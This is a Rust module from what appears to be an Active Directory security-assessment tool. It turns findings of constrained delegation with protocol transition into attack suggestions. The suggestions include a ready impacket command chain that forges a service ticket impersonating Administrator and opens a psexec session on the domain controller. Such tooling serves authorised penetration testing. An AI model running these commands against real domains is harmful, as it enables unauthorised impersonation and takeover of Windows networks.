#![allow(clippy::never_loop)]
use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Constrained delegation with protocol transition: S4U2Self+S4U2Proxy impersonation
    for d in result
        .constrained_deleg
        .iter()
        .filter(|d| d.deleg_type == "constrained-with-ptt")
    {
        let acct = sh_quote(&d.sam_account_name);
        let first_target = d
            .allowed_targets
            .first()
            .map(|s| s.as_str())
            .unwrap_or("cifs/dc01");
        suggestions.push(AttackSuggestion {
            id:       "constrained-deleg-ptt",
            title:    "Constrained delegation (S4U2Self+Proxy) - impersonate any user",
            severity: "CRITICAL",
            tool:     "impacket / Rubeus",
            command:  format!(
                "# Impersonate Administrator to {target} as {acct}:\ngetST.py -spn '{target}' -impersonate Administrator '{domain}/{acct}:<pass>' -dc-ip {dc}\nexport KRB5CCNAME=Administrator@{target}_{domain}.ccache\npsexec.py -k -no-pass {dc}",
                target = first_target, acct = acct, domain = domain, dc = dc
            ),
            why: format!(
                "{} has TRUSTED_TO_AUTH_FOR_DELEGATION - can forge service tickets for any user to {:?}",
                d.sam_account_name, d.allowed_targets
            ),
        });
        break; // one suggestion per scan to avoid spam
    }
}
